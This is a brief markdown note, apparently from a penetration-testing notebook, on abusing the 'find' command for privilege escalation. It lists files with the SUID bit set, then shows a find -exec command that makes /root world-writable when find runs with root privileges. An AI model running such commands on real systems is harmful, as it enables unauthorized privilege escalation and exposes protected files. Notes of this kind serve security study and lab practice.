# find
- find can locate all files with a suid bit 
```bash 
find / -perm /4000 -type f -exec ls -ld {} \; 2>/dev/null
```

- If the results from find show root as the user or group or both, you can use find to execute applications with those privileges. 
```bash 
# If find is executed with proper privledges
find . -exec chmod -R 777 /root \; 
```